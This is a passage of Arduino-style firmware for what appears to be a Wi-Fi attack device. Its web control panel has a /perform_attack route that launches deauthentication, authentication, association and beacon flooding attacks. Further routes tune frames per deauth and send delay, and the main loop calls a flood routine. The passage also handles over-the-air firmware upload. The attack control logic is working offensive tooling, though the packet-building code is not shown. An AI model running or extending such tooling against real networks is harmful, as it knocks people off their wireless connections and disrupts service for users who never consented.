  if (!ota_verify_and_commit(sum)) { otaFail(client, 500, "Checksum/verify failed"); return; }

  client.write(makeResponse(200, "text/plain").c_str());
  client.write("OK - update written, rebooting");
  client.stop();
  delay(500);  // let the response flush before we reset
  ota_reboot();
}

void web_stable(){
  sta_maintain();
  WiFiClient client = server.available();

  if (client.connected()){
    if (led) {
      digitalWrite(LED_G, HIGH);
    }
    String request;
    // Read the request line and headers only (up to the blank line). This
    // keeps a large upload body out of RAM: a firmware image is ~1 MB and
    // cannot be buffered into a String. Bounded in size and time.
    unsigned long hdr_t0 = millis();
    while (!request.endsWith("\r\n\r\n") && request.length() < 4096
           && millis() - hdr_t0 < 4000) {
      if (client.available()) {
        request += (char)client.read();
      } else {
        delay(1);
      }
    }
    String path = parseRequest(request);
    DEBUG_SER_PRINT("\nRequested path: " + path + "\n");

    // Firmware upload: stream the body straight to flash, then stop. On a
    // successful update handleOTA reboots and never returns.
    if (request.startsWith("POST") && path.startsWith("/ota")) {
      handleOTA(client, request, path);
      client.stop();
      if (led) { digitalWrite(LED_G, LOW); }
      return;
    }

    // Any other request: read exactly its (small) body so parsePost() sees it.
    long bodyLen = otaHeaderLong(request, "Content-Length");
    if (bodyLen > 0 && bodyLen < 8192) {
      unsigned long body_t0 = millis();
      long got = 0;
      while (got < bodyLen && millis() - body_t0 < 2000) {
        if (client.available()) {
          request += (char)client.read();
          got++;
          body_t0 = millis();
        } else {
          delay(1);
        }
      }
    }
    DEBUG_SER_PRINT(request);

    if (path == "/") {
      handleRoot(client);
    } else if (path == "/rescan") {
      client.write(makeRedirect("/").c_str());
      scanNetworks();
    } else if (path == "/perform_attack") {
      std::vector<std::pair<String, String>> post_data = parsePost(request);
      int attack_mode = 0;

      // Check which attack button was selected
      for (auto& param : post_data) {
        if (param.first == "action_type") {
          if (param.second == "Deauth") {
            attack_mode = DEAUTH;
          } else if (param.second == "Authentication") {
            attack_mode = AUTH;
          } else if (param.second == "Association") {
            attack_mode = ASSOC;
          } else if (param.second == "Beacon") {
            attack_mode = BEACON;
          }
          break;
        }
      }

      if (attack_mode != 0) {
        if(!isDeauthing) Serial.println("Attack Started: " + String(attack_mode));
        web_attack(attack_mode, request, path);
      } else {
        Serial.println("Unknown attack type received.");
      }
      client.write(makeRedirect("/").c_str());
    }
    else if (path == "/setframes") {
      std::vector<std::pair<String, String>> post_data = parsePost(request);
      for (auto &param : post_data) {
        if (param.first == "frames") {
          int frames = String(param.second).toInt();
          frames_per_deauth = frames <= 0 ? 5 : frames;
        }
      }
      client.write(makeRedirect("/").c_str());
    } else if (path == "/setdelay") {
      std::vector<std::pair<String, String>> post_data = parsePost(request);
      for (auto &param : post_data) {
        if (param.first == "delay") {
          int delay = String(param.second).toInt();
          send_delay = delay <= 0 ? 5 : delay;
        }
      }
      client.write(makeRedirect("/").c_str());
    } else if (path == "/stop") {
      deauth_channels.clear();
      chs_idx.clear();
      isDeauthing = false;
      client.write(makeRedirect("/").c_str());
    } else if (path == "/led_enable") {
      led = true;
      digitalWrite(LED_R, HIGH);
      client.write(makeRedirect("/").c_str());
    } else if (path == "/led_disable") {
      led = false;
      digitalWrite(LED_R, LOW);
      digitalWrite(LED_G, LOW);
      digitalWrite(LED_B, LOW);
      client.write(makeRedirect("/").c_str());
    } else if (path == "/status") {
      handleStatus(client);
    } else if (path == "/refresh") {
      client.write(makeRedirect("/").c_str());
    } else {
      handle404(client);
    }

    client.stop();
    if (led) {
      digitalWrite(LED_G, LOW);
    }
  }
  flood_web(selectedNum);
}
